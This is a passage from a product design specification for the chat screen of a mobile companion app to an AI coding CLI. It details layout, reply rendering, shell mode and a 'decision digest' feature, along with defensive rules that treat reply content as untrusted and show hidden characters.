    **Ask about this**, each at least 44 dp tall. Quote inserts `> selected text` and a line break (no blank line, US-204) at the caret **in the composer textarea itself**
    (not an attachment chip) and focuses the box (`composer.insertQuote(text)`); Copy copies the selection (toast "Copied"); Ask about this opens the
    side question (SC-99) with the input starting `About “<selection>”: ` and the caret at its end, so the user types the question. All three clear
    the selection; the selection survives live updates of the transcript (the menu only follows it). No menu for a selection in the message box.
  - **Working line** (§24 S6, §28 W2): three 4 px dots in `--fam-brand`, animated in sequence (static under reduced motion),
    **no cat**; then a verb, then muted ` · 18s · thinking · 893 tokens` (single spaces around "·"; the phase is thinking /
    running a command / reading 2 files / editing app.ts / waiting for you; tokens when the seed has them; durations through
    `Fam.format.duration`, so "3h 0m" from an hour; tokens through `Fam.format.tokens`). 4 px between the last block and the
    line, 6 px between dots and verb, **no stub of the timeline rule** above or beside the dots. The verb is chosen per turn by
    a deterministic hash of the turn id, and changes every 8 s while the turn runs, from our own cat-themed list: Prowling… ·
    Pawing through… · Sniffing around… · Kneading… · Pouncing… · Purring… · Stalking the bug… · Batting at it… · Chasing the
    cursor… · Whisker-twitching… · Tail-flicking… · Stretching… · Circling… · Tiptoeing… · Perching… · Eyeing it… · Nudging… ·
    Pacing… · Untangling yarn… · Sharpening claws…. Never the extension's words. From 840 dp with a hardware keyboard "Esc to
    stop" shows on the right. During compaction the verb is "Compacting conversation" with the token count falling.
    **The count is live** (US-023.4, DEC-195): it is the count of the CLI's own status line, read every 0.5 s while the chat is on screen, and never below what the
    transcript recorded. The CLI shows none while reply text streams, so the last figure holds then. Between two seconds only the number is
    redrawn. On compact the count comes before the phase and
    the agents, which give way first (the agents are in the composer too).
  - **Timeline** (§24 S6): one timeline per turn: assistant text lines between groups sit on the same vertical rule with a
    grey 6 px dot, so a turn reads group → text → group → working line. **Group header while running**: the present tense of
    the current call ("Running a command…") then muted "3 tool calls ›" plus "· 1 running" while agents run. **When done**: the
    past-tense summary plus a green diff stat, e.g. "Ran 2 commands, used a tool, created a file +42". **Agent rows inside a
    group**: "label: current action" ("Explore: Reading migrations/0042.sql"), muted, ellipsized. A **workflow call** is one
    group: running "Running workflow review-changes · Verify (2 of 2) · 4 agents" with the dots, done "Ran workflow
    review-changes · 2 phases · 6 agents · 4m 12s"; › opens SC-98 (§31).
  - **Context and compaction** (§25 T2-T3; US-218, DEC-186): a 16 px ring in the composer footer after `/`; tapping it opens SC-88.
    **Compact now** (ring popover, command menu, session menu, the error row) runs at once when the session is idle; while a turn
    runs or a card waits it is held as the last block of the transcript, "Compacts when this turn ends.", once, with only
    **Remove**, and runs at the turn end without a `/compact` bubble. With queued messages ahead of it, it reads "Compacts after
    the queued messages are sent or removed." until none is left ahead. The divider reads "Compacted · 97% of 1M context · 14:32"
    ("Auto-compacted" when the CLI did it); a tap shows "168k → 21k tokens" and the summary; a record without the numbers says
    what it has (never "null"); long words wrap. An error "Prompt is too long." has a **Compact now** button under it; other
    errors do not. Refused with the reason when read-only or not connected. The phone never compacts before a send (SPK-43), and
    it never sends `/compact` on its own (auto-compact and re-queue is an owner question, PARITY 20.1).
  - **Composer** (§25 T4, §32): see the composer bullet; the footer order and the overflow ⋮ are in the composer toolbar.
  - **Agents** (§30): the agents chip is the live count and the last item to overflow; SC-85 is the Agents panel.
- **R4 amendment: floating layout (owner requirement 2026-12-22, typed in this project's session and confirmed "follow the
  recommendation" in the familiar-vscode session; DEC-151, US-176; it wins over any older bullet, including "the app bar and the
  composer are sticky and take layout space")**: "the chat panel should be 100 % text area, and the toolbar should only float",
  "when scrolled to the bottom, the text is not blocked by the chat area".
  - The transcript (`.fam-body`, the one vertical scroller) fills the **whole** screen. The **header stack** (app bar, sub-bar, banner
    line) floats over its top; the **dock** (composer text box, toolbar and status rows, queue, "Needs you" bar, card dock) floats over
    its bottom. Both are opaque with a 12 dp gradient fade and no backdrop-filter; rules, padding and keyboard handling are in §0
    "Sticky versus floating".
  - **Acceptance (all checks in the CORE presets plus 200 % font; `tools/acceptance/checks/floating.js`; the R-rules of §0 in brackets)**:
    FL-1 last line fully visible at the bottom, no further, padding = dock height (R1, R3); FL-2 first line fully below the header, no
    further, padding = header height (R2, R3); FL-3 the composer grows from 1 to 12 lines and shrinks, the last line stays above the dock
    in the first frame of each change and a view at the end stays at the end (R1); FL-4 Shell state, and a banner under the header (R1,
    R2); FL-5 "Needs you" bar and the pinned prompt stack without covering content (R1, R2); FL-6 on-screen keyboard open then closed
    (phone, 200 % font; R1, R2); FL-7 negative probe, a padding forced to 0 makes the measurement fail (R1, R2); FL-8 no `backdrop-filter`,
    bars positioned over the transcript (R4); FL-9 the bars take the pointer and the fade strips do not, no horizontal overflow, one wrapper
    element (R5). The fold rules are checked
    by the run invariants (nothing interactive within 24 dp of the fold, none on the hinge).
  - Posture notes: **phone, book, tablet**: the dock overlaps the transcript's bottom and the padding follows its height (about 108 dp
    for one line plus footer, 214 dp with six lines); **tabletop**: the dock is the lower half (below); **compact height**: header 40 dp,
    dock at most 40 % of the screen, so the visible band is smaller but never covered; **200 % font**: the header stack grows with the
    font scale (about 131 dp) and the padding follows.
- **R3 amendments to this screen (owner feedback 2026-12-22; they win over any older bullet)**:
  - **Sticky prompt (OF3, lib `chat-19`)**: while a long response scrolls, the user message that started the turn in view stays pinned at
    the top of the chat scroller as one compact strip: the text clamped to **2 lines (1 line at compact height)** on an accent tint with a
    2 px accent start edge and a 1 px bottom line, plus a chevron button. It is `position: sticky` with **zero layout height inside the one
    transcript scroller** (so no layout shift, no second scroller), mounted before the banner line and offset by the **floating header
    stack** (owner requirement 2026-12-22, DEC-151): its top edge sits flush under the bottom of the stack (below the fade), never
    covered by it, and its jump scrolls the prompt to that edge.
    **Rule**: it shows the LAST user message whose top has scrolled above the top edge; nothing shows while none has (the top of the
    transcript, a short session). The next prompt **pushes it up and out** as it arrives, like a native sticky header, then the strip shows the
    new prompt, so two prompts never overlap. **Tap the text** = scroll so that prompt starts at the top edge (focus moves to its message
    actions; its own strip is then hidden); **the chevron, a press-and-hold (touch) or a right-click** expands it to at most **6 lines (3 at compact
    height)** and collapses it again; a swap collapses it. Region name "Your message for this turn"; text button "Go to your message: …";
    chevron "Expand message" / "Collapse message". Rewound prompts never pin. In the tabletop the strip is in the upper half (24 dp clear
    of the fold); in the book it stays in the chat half. Cost per scroll event O(n) over the rendered prompts (windowed to 80 items).
  - **Tables (OF4, lib `chat-20`; B3, DEC-170)**: a GFM table is a real `<table>` in a block of: a 24 px bar (muted "5 columns, 4 rows" left, a
    **Copy table** icon button right), the table and, past the cap, **Show all N rows**. **Cells wrap first** (at least 6 characters wide); the table is
    as wide as the pane and scrolls sideways (focusable, named "Table, 5 columns, 4 rows") only when those minimums do not fit; the page and the
    transcript never do. **Alignment** (DEC-191, familiar-vscode's rule): what the delimiter row says holds for the whole column, header included; else the
    header is **centred** and the body follows its filled cells: numbers and amounts (sign, currency mark or code, grouped digits, %, a unit) **right**,
    short values (at most 16 characters, or a date or time: a status, yes or no, an id, a type that repeats) **centred**, names, paths and sentences
    left. A right or centred value never breaks; empty, `-`, dash and `n/a` cells decide nothing. Header row bold with a 1 px muted bottom line;
    **clean lines**: only horizontal 1 px rules between rows. Cells hold the inline Markdown subset (code, emphasis, links, paths, escaped `\|`); raw
    HTML and remote images stay text, `javascript:` links are blocked. **Copy table** opens a menu: **Copy as Markdown** (the GFM source with its
    alignment row, `|` escaped) and **Copy as TSV**; both copy **every row**; snackbar "Table copied as Markdown / TSV". **More than 50 body rows**
    (`tables.MAX_ROWS`): the first 50 render and "Show all 120 rows" reveals the rest; more than 500 further rows come 500 at a time ("Show 500 more
    rows"). **More than 50 columns** (`tables.PAGE_COLS`): 50 show and **Show 50 more columns** adds the next. A row is cut at the header width; a row
    missing at most 3 cells is padded with empty ones, a shorter row is left as it is, so drawing and copying cost the cells that exist, not rows x
    columns. Rows and columns are appended, never drawn again. Past **1,000,000 shown positions** (rows x columns) the next step shows the table's
    **source** instead ("Too large to show as a table. This is its source."). Cell markup, formulas included, is drawn up to one budget per step (the first drawing's header and
    rows share it); the cells after it show their source text, and the page holds fewer such tables. A header-only table renders its header. Seed: session "Try new router (fork)" (s13)
    ends with four demo turns (§F.10).
  - **Reading replies (B3; DEC-168..DEC-173; libs `system-08`, `system-09`, `system-10`)**. All reply content is untrusted: nothing in it runs,
    nothing is fetched and nothing is written to disk.
    - **Code blocks** (US-198): a header that stays in view while the block scrolls (under the sticky prompt) with the **file name** from the fence
      ("ts src/app.ts", "ts title=x.ts", "ts:src/app.ts"; a link when the file exists) or else the language ("text" when none), and three buttons
      **Copy code**, **Wrap long lines** (on by default; kept per block), **Open in code viewer** (SC-103). **Every line shows**: no fold, no "Show more", no
      size above which the colours stop (DEC-191). The first 100 lines (or 4,000 characters) are coloured at once, each further piece of that size when it
      comes near the view (plain text until then), so a block of 30,000 lines is drawn within 250 ms. A line of more than 500 tokens is plain text, and a
      line naming more than 100 paths or addresses has no links: each token and each link is an element (technical safeguard). Monospace is never larger than the body text and never bold
      (also inside headings and bold text). HTML, JavaScript, Go, Python, Bash, scripts and text are **source only**.
    - **Inline code**: its own colour (VS Code textPreformat in the default look; a selected code theme's string colour, moved until it reads at 4.5:1)
      on an 8 % tint, no underline, weight 400.
    - **Local paths** (US-199): in inline code, plain text, code blocks and Markdown link targets, a path is a link **only when it exists** on the
      session's computer (checked when the reply is drawn; offline or missing stays plain). Look: mono, **dotted** underline, path colour. A tap
      checks again and opens the file (SC-31, a folder in Files), else snackbar "File not found on <computer>.". Nothing opens on render.
    - **Web addresses**: **solid** underline, arrow, web colour; the real target is shown (`label (url)`, IDN as `xn--`). A tap opens the dialog
      **"Open in browser?"** (mail: "Open in mail app?") with **Host**, **Address**, "Written as" when the text holds hidden characters (shown as
      `<U+202E>`), a warning for an IDN host or a user name before the host; **Cancel** (focused) and **Open in browser**. `javascript:`, `data:`,
      `file:` and other schemes are struck-through text "(…, link blocked)".
    - **Long press, right click or Shift+F10** on a link: a menu **Open**, **Copy**, and for a path **Show in folder**.
    - **Drawn formats** (US-201, US-202; detection shared with familiar-vscode, prose never guessed): a fence of **mermaid, drawio** (or `xml` with
      draw.io content), **excalidraw** (or `json` with a scene), **svg, csv, tsv, math** is one box with **Preview | Source**, **Copy <noun> source** and
      **Open <noun> full screen** (SC-100). Preview is the default; the choice is kept per block. States: "Drawing <noun>…", drawn, gated (Mermaid),
      error ("Diagram error: …", "Table error: …", "Picture error: …", "Formula error: …"; Source is shown). Pictures pan and zoom inside the box as
      Mermaid does; draw.io with several pages has a **Diagram page** picker; light and dark redraw. A draw.io or Excalidraw drawing past its budget
      says "it is too large to draw". CSV and TSV are the table above with plain-text cells. No PDF, Office or HTML rendering in chat.
    - **Math** (US-203): `$…$`, `\(…\)` inline and `$$…$$`, `\[…\]` blocks, drawn as MathML; money ("$5 and $10", "US$5"), code and `\$` stay text;
      until loaded or on an error the TeX source shows. No links or raw attributes from a formula.
    - **ANSI** (US-204) colours in the **output of a program** and in a fence that says `ansi`, or names no language and starts with colours (16 theme colours
      readable at 4.5:1 on the code background; 256 and true colour mixed toward the text; bold is the bright colour, never weight). Where another escape
      sequence (a cursor move, a line clear, a title) is dropped the mark **␛** stands, one for a run. A line of more than 2,000 characters is laid out in
      boxes of that length, since a browser takes quadratic time to break one long line (1,400,000 characters: 9.9 s, now 0.7 s); selecting and copying it is
      unchanged. A fence that names a language is code: its escape codes
      show as `<U+001B>`, on the screen and in its copy.
    - **What a tool was asked to do is never read as terminal output** (US-022): a command, an argument, a pattern shows every character it has, with the escapes
      of the approval card (`\u001B`, `\u202E`, `\u000D`, tag characters), in the tool row, the Agents panel and the working line. A one-line form of a
      command with more lines ends in "… +2 lines"; the prompt of a sub-agent is shown whole.
    - **Hidden characters** are one set for everything a person reads, approves or copies (`Fam.text`): controls other than tab and line feed, a lone carriage
      return, U+2028 and U+2029, all that Unicode calls default ignorable (soft hyphen, fillers, zero-width, bidi, tag and variation characters), U+2800 and
      U+FFF9 to U+FFFB. **In prose, code, program output and their copies** the joiner and non-joiner (U+200D, U+200C) stay where they spell a word: between two letters
      of a cursive script (Arabic, Syriac, N'Ko, Mongolian, Adlam, Hanifi Rohingya), or beside a virama inside a word of an Indic script (UAX #31; Malayalam also at the end
      of a word); two in a row, or anywhere else, they are seen. In a card (a plan too), a tool input, a diff, an address, a path and a name they are always seen. The
      others show as `<U+202E>`, or as `\u202E` in cards, tool input and the terminal's questions, whose title and options are one line each (a line feed in them shows as `\u000A`); there every row of the title, the first one too, and the input stand behind a bar (`  │ `), so no text of the question can look like an option. A Windows line end counts as a line feed, but in a
      card and a command its carriage return is shown too. An emoji keeps the joiners and selectors that make it. A lone carriage return in the output of a
      program starts a line. Copying a reply, a code block, a table or a diagram's source copies what is shown; copying a message **the person wrote** copies it as
      written, and a copied path stays exact.
    - **Alerts** (US-204): `> [!NOTE]`, TIP, IMPORTANT, WARNING, CAUTION are a note block with icon and word; the marker alone or escaped stays a quote.
      Quotes nest at most 32 levels (technical safeguard: deeper marks show as text).
    - **Your own message** (US-204): lines that start with ">" are quote blocks, no blank line around them; Copy keeps ">".
    - **Large item**: **Open** shows it in SC-103, paged (no "open on the computer").
    - **Safety net** (DEC-173): the page policy refuses everything it does not name (`default-src 'none'`): no remote image, style, font or connection,
      no frame by address, form target or base address, no inline script or handler; drawn SVG loses scripts, handlers, outside references and links.
      Every renderer takes time linear in the reply: 200 KB of hostile input is drawn or refused within 2 s (a 200 KB address tail in 50 ms).
    - **No reply freezes the screen** (US-200, US-203): a reply of up to 64,000 characters is on screen within 200 ms on the reference desktop, and so
      is each further page. Nothing is cut; what is costly comes a page at a time, a window or as source, and stays reachable and copyable:
      - a reply's page holds at most 200 blocks and about 50 ms of drawing ("Show N more blocks" / "Show all" appends the next); a paragraph, heading or
        list too large for a part of a page is cut into pieces, and a quote, alert or list item too large for a page into pieces that join (one alert
        title, one heading, one list number);
      - what a **formula** produces is counted **while it is typeset** (the vendored Temml is patched for this, `NOTICE.md` 9): the formulas of one page
        (or table step, or preview) share a budget of **2,000 table cells**, **30,000 elements built or written** and **20,000 tokens put back by
        macros**, whatever produced them (padded rows, CD diagrams, copying commands, macros). The formula that runs out, and the ones after it that
        need more, show their TeX source with the reason ("Formula error: …"); so does a source of more than 8,000 characters. No formula is judged
        by reading its source;
      - a **diff** and a **compaction summary** come 500 lines at a time; a **digest card** shows 20 rows and 20 answers per question, then more;
      - **your own message** draws up to 200 file chips and 500 quote blocks; the text after them shows as written (">" marks kept).
  - **App bar ⋮ menu (OF1, OF6, OF8)**: see the ⋮ menu bullet below; Bookmarks opens SC-86 for this session (with a one-tap switch to all sessions).
  - **Bookmark toast (OF5)**: bookmarking a response shows the snackbar **Saved to Bookmarks** with **View**, which opens SC-86 on this session. Removing
    a bookmark shows no snackbar.
  - **Session folders (OF8)**: added folders show as a small "+N folders" fact after the computer in the subtitle (from 600 dp) and as the list "Folders" in
    ⋮ › Details (the working folder first, each added folder tagged "added"). They are read from the transcript's folder records, never stored by the app.
  - **Composer entries (OF2)**: the "+" menu adds **Side question** (after a separator); sending text that starts with `/btw` (`/btw <question>`)
    opens SC-99 with that question and **never sends it to the conversation or queues it**; the draft is cleared. A message that only contains
    the word "btw" is a normal message.
  - **Shell mode (owner requirement 2026-12-22, via familiar-vscode; US-174, DEC-149; lib `system-16` `Fam.lib.system.shellMode`, row in chat-01)**:
    the CLI documents a `!` prefix: the command and its output go into the context and the model replies to the output; text pasted that starts with `!`
    into an empty prompt switches to shell mode; while a turn works the command waits until the turn ends; in a sandboxed session it usually runs outside
    the sandbox. Both products share one mental model, so the composer behaves like the extension's. The record shape was recorded by familiar-vscode on
    CLI 2.1.348 (2026-12-22) and the transcript follows it exactly:
    | Topic | Rule |
    |---|---|
    | Enter | A `!` **typed** in an **empty** box (the `!` is consumed), or text starting with `!` **pasted** or dropped into an empty box (one leading `!` removed), enters **Shell**; also Command menu and + menu **Shell command** (insert `!` equivalent). Typing `!` in a non-empty box is a normal character |
    | Never by program | Quote (`insertQuote`), bookmark prefill (`prefill`), "Mention in chat" and any `insertText` never enter Shell and never produce a leading `!` in an empty box (the insert is refused, the draft is untouched). Nothing auto-sends |
    | Look | A **Shell bar** above the field: chip `$ Shell ×` (a button, name "Shell mode. Leave shell mode", 28 dp high, 44 dp hit) and muted "on <computer>". The field is monospace at the code-type tokens (`--fam-code-fs`, `--fam-code-lh`, resolved against the composer text: x-height 0.85-0.90, pitch <= 0.80, D.1) on the code background; placeholder "Command to run…" |
    | Leave | Backspace on the empty box; Esc with a hardware keyboard (before any Stop rule); a tap on the chip. The typed text stays as the draft. A message that starts with `!` (reachable by editing) is never sent: Send is off with "A message cannot start with "!". To run a command, use Shell command in the + menu." |
    | Send | Same path as a message: the same sanitiser (control and bidi characters dropped, line breaks normalised), no size limit (DEC-150), Enter / Send. Shell ends after the command is sent (never "sticky"). Send is named **Run command** (**Queue command** while a turn works) |
    | Working | The command is **queued** (queue row `$ cmd`, tag "Queued") and sent when the turn ends; the line under the field reads "Runs when the turn ends"; placeholder "Command to run when the turn ends…". On the real CLI a command queued behind a turn most likely appears as a `queue-operation` record **[UNVERIFIED]**; the app keeps its own queue and shows no record until the turn ends |
    | Sandbox | **No sandbox claim is made.** Whether a command runs outside the sandbox is documented, but the sandbox state of a session is not readable from the transcript or the record (familiar-vscode, 2026-12-22), so "Runs outside the sandbox" is dropped for parity: the same product must not state something only one side can know |
    | Paste | A command of more than one line shows the warning "These N lines run as a shell command on <computer>. Check them before you send." (warning tone, in the hint line) |
    | Unavailable | Read-only (the composer is replaced by the read-only line, so Shell cannot start; the menu rows are disabled with the read-only reason) and offline (typing `!` leaves it as text and shows "Not connected to <computer>. A shell command is never queued offline."; a command is never queued for later; rows disabled) have the same reasons as Send. A session waiting on a card: the command can be typed, Send is off with "A card is waiting for your answer. Answer it first; nothing is sent to a session that waits on a card." |
    | Record shape | **Input:** a `type:"user"` record whose whole content is `<bash-input>cmd</bash-input>`. **Output:** a second `type:"user"` record whose whole content is `<bash-stdout>…</bash-stdout><bash-stderr>…</bash-stderr>` (both tags always present, empty or not). **Then:** an assistant reply that comments on the output. No `tool_use`, no `isMeta`, **no exit status field**, so none is shown. In the store these are `{type:'user', text}` entries; `origin` ("phone") is app-side metadata of the input entry |
    | Strict parsing | A record is a shell row only when its **whole** content is exactly one `<bash-input>` element, or exactly the two output elements in order. Text that merely contains `<bash-input>` mid-string, lacks its closing tag, repeats the element or has only one output element is a **plain user message** (a normal bubble), never a shell row. Text inside the tags goes through `Fam.text.safe`: control characters, escape sequences (ANSI) and bidi controls are shown visibly, as in approvals, never interpreted |
    | Transcript | The two records are **one user-initiated shell row**, never a tool call (no timeline dot, no tool name, no bubble, no message menu; not a prompt for the sticky prompt, turn stepping, the command menu's history or the side question): `$ cmd` in code type on the code background with a 3 px accent bar; **stdout and stderr as two parts**, each **folded after 6 lines** ("Show all"), stderr labelled "stderr" and marked (error colour and bar); "Running" while the output record is missing, "No output" when both are empty; "from phone" / "from computer" **only when the origin is known** (SPK-53 rule; a row without `origin` has no label). The model's reply follows as a normal assistant message (simulated) |
    | Seed | Session s05 "Update README badges" ends with two commands in the recorded shape: `git status --short` (stdout 2 lines, from phone) and `npm test` (stdout 2 lines, stderr 10 lines folded to 6, origin unknown) |
    | Fake shell | `echo`, `pwd`, `whoami`, `ls`, `git status`, `seq N`, `npm test` (10 stderr lines); anything else: stderr "bash: x: command not found" |
    | Open items | The queued record (`queue-operation`) and any record for a command interrupted mid-run are [UNVERIFIED]; the sandbox state is unreadable (IS-09) |
    Store: `ui.shell.<sessionId>` (Shell state restored with the draft); the queue item carries `shell: true`. Checks: SH-1..SH-11 in `checks/shell-mode.js`.
    | Decision digest | In Shell state a digest **tap still sends** (the shell draft and the Shell state stay untouched); putting a digest text in the box (long press, Undo, Something else…) is **refused** with "Leave shell mode to put this in the box." (§SC-15 Decision digest) |
  - **Decision digest (owner request 2026-12-22, via familiar-vscode; US-177..US-182, DEC-152, DEC-153, DEC-154; libs `system-17` core and `system-18` rows, sheet SC-102)**:
    the assistant ends a reply with **one fenced block tagged exactly `familiar-digest`** holding JSON `{"v":1,"items":[...]}`. The transcript draws rows in place of
    the fence, a chip in the composer footer counts what waits, and a sheet lists everything. Schema, parser, sent text, answer detection and Seen are those of
    familiar-vscode (`docs/chat-panel/design/decision-digest.md` and `digest-vectors.md`, branch feat/digest-core, tip b1ea243; MIT, same owner) and are
    checked against the shared corpus area `digest` (suites digestBlock, digestParse, digestRows; DEC-154). The text is untrusted: nothing runs, opens or sends from it.
    | Topic | Rule |
    |---|---|
    | Block | Items are `question` (`id` matching `^[A-Za-z0-9][A-Za-z0-9._:-]*$`, `text`, `options[{label, recommended?}]`) and `decision` (`n` 1..2^53-1, `text`, `choice?`, `evidence?`, `undoable?`, `undoNote?`). Other kinds are skipped, extra fields ignored, one bad item is dropped and counted ("N items could not be read"), a key used twice in a reply drops both, `multi` is invalid, only the first `recommended: true` counts. `v` other than 1, not JSON or a fence never closed: the block stays an ordinary code block followed by a note ("This list uses a newer format. Update Familiar to use it" or "This list could not be read."). JSON deeper than 256 levels is not a digest (the one technical safeguard; nothing else is limited, DEC-150) |
    | Fences | CommonMark style: an opening line of at most 3 spaces then 3 or more backticks (info string without backtick) or tildes; closing line of the same character, at least as long, nothing after it; a fence inside a fence is text; an indented (4 spaces) fence and a fence in a list item or quote are not looked for. The info string must be exactly `familiar-digest`. Only **assistant records of the main thread** are read: never a user prompt, shell record, tool result, file content or subagent text |
    | Fallback | With no fence in the reply, a numbered list after the heading "Decided for you" (outside any fence; `1.`, `2)` or `#7` forms) gives **decided items only**, tagged "Read from text"; a question is never guessed from prose. The list stays readable in the reply |
    | Card | The fence is replaced by a card (column <= 720 dp, 8 px corners): header "Decisions", summary ("2 decisions waiting · 6 decided"), text button **Open all** (opens SC-102), rows. Question row: id chip (monospace), the text in full (a long one ends in "…" followed by **Show more** in the same paragraph, after 3 lines or about 240 characters), age, an **Explain** icon button, option buttons (48 dp high, 8 dp gaps, they wrap, never scroll sideways, **a button never truncates what it sends**), **Something else…** (or **Reply…** when there are no options), hint line "Message to the agent". Recommended = filled accent **and** the word "Recommended" (never colour alone). Decided row: `#n`, text, "Chosen: …", "Evidence: …" (plain text, never a link), and 48 dp **icon actions** at the head: **Undo** (absent when `undoable` is false: the `undoNote` shows instead), **Explain**, **Seen**. A seen row **stays** where it is with a green check. Rows that are no longer open are one muted line (Answered: text · Answered in the session: text · Undo requested · Replaced by a newer version); a tap expands it, and a decision still offers Explain |
    | Explain (US-208) | Sends **one visible message** of the user's own, the string familiar-vscode's `explainText` builds ("Explain decision #12 (\"title\") in plain, simple language before I decide: what changes for me, why, and what Undo would do. Do not change anything yet. Answer in the language I have been writing in."; the title is left out when the composer would have to show it first). It marks nothing. In draft mode, bypass, or where a tap cannot send, the text goes in the box. Once until the agent replies: the row says "Asked" and the button is off |
    | Hidden characters | Every string the assistant supplies (text, label, choice, evidence) is shown in full with control, bidi, zero-width, tag, separator and other default-ignorable characters made **visible** as `<U+200B>` chips, as in approvals. An option with such a character is **not a button** (plain text and "This option has hidden characters. Use "Something else…"") and is **never marked recommended**, also when the assistant marked it |
    | What a tap sends | Only `{id}: {label}` or `undo #{n}`, built by the app from visible parsed fields (`system-17` `answerText`, `undoText`; the UI names an item, an option index and a revision, never text). A plain prompt: **no biometric**, because biometric only signs approvals; it **never answers a permission or question card**; it appears at once as a visible user message and a user bubble, then the row reads Answered |
    | Gestures | **Tap** (release on the button) sends; **press** shows after 150 ms the exact string above the finger ("Sends" and `O-4: yes`), sliding off cancels; **long press** (500 ms, haptic tick) takes the other route and the preview reads "Put in the composer"; **Shift+click**, Shift+Enter, right-click and the context-menu key do the same on a keyboard or mouse (right-click opens "Send" / "Put in the composer"); **TalkBack custom actions "Send" and "Put in the composer"** on every option (the Android contract; the prototype shows them as that menu), and the button name reads "yes, recommended. Sends O-4: yes". A one-time hint under the first row ("Touch and hold to edit before sending") disappears after the first use. Double tap: one flight per item, the second is ignored |
    | Setting | Settings > Sessions > **Answer buttons send at once** (`settings.digestAnswerSends`, default on). Off ("draft" mode): a tap puts the text in the composer and a long press sends; the two gestures swap and the hint reads "Touch and hold to send now" |
    | Draft route | The text goes at the end of the composer after a blank line when a draft exists, **never replacing** it, and the box takes focus (the sheet closes). Refused in **Shell state** ("Leave shell mode to put this in the box.", draft untouched) and **read-only** (no box). A label that is **longer than 200 characters, holds a newline, an `@` mention token, an `[Image #n]` token, or starts with `/` or `!`** is sent **only** through this route, whatever the gesture, and its button says "Opens in the box first" |
    | Bypass | In **bypass-permissions mode a tap puts the text in the composer as a draft instead of sending** (mobile only; a line says so). Reason: in that mode no approval card can stand between a misleading label and an action |
    | Undo | Two steps. Step one: **Undo** puts exactly `undo #{n}` in an **empty** composer (a whitespace-only draft counts as empty and is replaced, so the box holds exactly `undo #{n}`) and sends nothing; with a **draft** in the box Undo is **refused** (nothing is written, the draft is untouched) and says "Send or clear your message first, then Undo.", because the sent text must be only `undo #{n}`; step two: the user sends it from the composer. The row then reads "Undo requested". The verb is fixed and not localised |
    | Something else… | Puts the quoted question (`> line` per line, hidden characters removed) and `{id}: ` in the composer; nothing is sent |
    | Seen | Local, per client, per revision (`ui.digest.seen.<sessionId>`: key and reply id only, never text); turns the check green and lowers the count, the row stays; no message is sent; there is no "Accept" |
    | Revisions | Every action carries the row's revision (reply id and a fingerprint of the item, client-local). A tap on an older revision **sends nothing**, the rows redraw from the latest and the snackbar and a polite announcement say "This changed. Review it again." A later reply with the same key supersedes an open one; an answered one stays answered. A queued tap whose item changed lands as the user's message (the text they saw), does not answer the newer revision, and that row shows "This changed. Review it again."; one answered in the meantime shows "Answered in the session" |
    | Answer detection | A prompt answers an item when it starts (after blanks) with the exact id, blanks and `:` (case sensitive; the longest open id wins), or with `undo`, blanks, an optional `#` and the number; only the latest open revision; a prompt without this app's record is "Answered in the session" |
    | Guards (US-181) | **A card is pending**: a tap is refused ("A card is waiting for your answer. Answer it first; nothing is sent to a session that waits on a card."), one line at the top of the card or sheet and `aria-disabled` buttons; the box still takes a long press. **Offline**: buttons disabled with "Not connected to <computer>. You can put the answer in the composer."; a digest tap is **never held in the offline outbox** (its revision cannot be checked); the draft route works. **Read-only**: both routes off, "Read-only: attached in Terminal on <computer>. Continue it here first." **Working**: the tap is queued (queue row `O-4: yes`, tag Queued; the row says "Queued until the agent is free"). **Shell state**: a tap still sends and leaves the shell draft and the Shell state alone; putting text in the composer is refused. A digest string cannot start with `!` (the id starts with a letter or digit), so it can never become a shell command |
    | Needs you | A digest question **blocks nothing**: it never counts as "Needs you", never enters the Needs you section, the sticky bar, the sidebar bell or a notification. A digest row says "Message to the agent" and never uses the card chrome's Allow / Deny wording; it must not be mistaken for a signed question card (which needs a biometric) |
    | Chip (DEC-153) | In the composer footer **after the agents chip**: a checklist glyph (our own set), the count (`99+` above 99), the word "waiting" from 840 dp, and a 7 px `--fam-warning` dot (decorative; the text stays `--fam-fg`). Visible only when something waits; **quiet** (muted, no dot, "decided") while only unseen decisions stand; hidden at 0 and 0. Name "{n} decisions waiting. Open the list". Overflow order **clock, model, ring, mode word, chip, `/`**; a chip that moved is the ⋮ menu row "Decisions · {n} waiting" and the ⋮ button carries a 7 px dot while something waits. The Command menu (SC-22) row **Decisions** (hint "{n} waiting", "{m} decided" or "None") is always reachable and opens the empty state when nothing exists |
    | Copy | Keys follow familiar-vscode's `digest.*` (shared): Decisions · {n} waiting · {n} decided · {n} decisions waiting. Open the list · {waiting} decisions waiting · {decided} decided · Nothing waiting · {decided} decided · Waiting for you · Decided for you · Earlier · Recommended · Something else… · Reply… · Undo · Seen · Show more · Queued until the agent is free · Answered: {text} · Answered in the session: {text} · Undo requested · Replaced by a newer version · Not sent · This changed. Review it again. · Read from text · No decisions yet / When the agent asks you something or decides for you, it appears here. · {n} new. Show |
    Seed (checks DG-1..DG-24 in `checks/digest.js`): **s15 "CLI flags review"** carries an earlier answered question (`O-2`, answered by a prompt this app did not send), a reply with a digest block (questions `O-9` with a mention label that goes to the box and `O-4`; decisions `#12` undoable and `#13` not undoable) and a **hostile** reply (`O-20`: bidi override and zero-width characters in the text and two options, the "recommended" one is not marked); **s22 "Docs sweep"** ends with the numbered fallback list. Store `ui.digest.seen.<sessionId>`, `ui.digest.hint`, setting `settings.digestAnswerSends`; bus `chat:composer:put`.
- **App bar** (one row; 48 dp, 40 dp at compact height, per R2 above; earlier text had 44 dp for compact):
  ```
  [←] ● Fix flaky login test ⚠      [>_] [🗀] [pulse] [⋮]
  ```
  - ← only below 840 dp (no ☰; the drawer opens by edge swipe); from 840 dp neither ← nor ☰ (the sidebar is visible and
    its collapse toggle lives in its header) (brief §11 G3).
  - The session status icon (§D.2) before the title. Title 15 px semibold, one line, ellipsis; no subtitle on compact
    (computer is in ⋮ › Details); from 600 dp a 12 px muted subtitle "<computer>[ · Updated <age>][ · +N folders]" may follow the title on the same line. At
    font scale ≥ 1.5 the title may wrap to 2 lines and the subtitle and the folder and git line move to ⋮ › Details (brief §7.2).
  - **Folder and git line** (DEC-166, US-196; supersedes PARITY D-31, the familiar-vscode header's left group): one 18 dp row under the title at every width,
    inside the 48 dp bar (40 dp on compact height), 12 px, in this order: **folder** (the last segment of the session's folder; the full path is its name),
    **wtree** (only in a linked worktree; the name "Git worktree <name>"), **branch**, **diff** "+357 −77" of the session's own edit lines (DEC-155; a button
    that opens Changes, plain text in the terminal view) and the **pull request** "#<n>". Each kind has its own glyph colour; the words are muted and
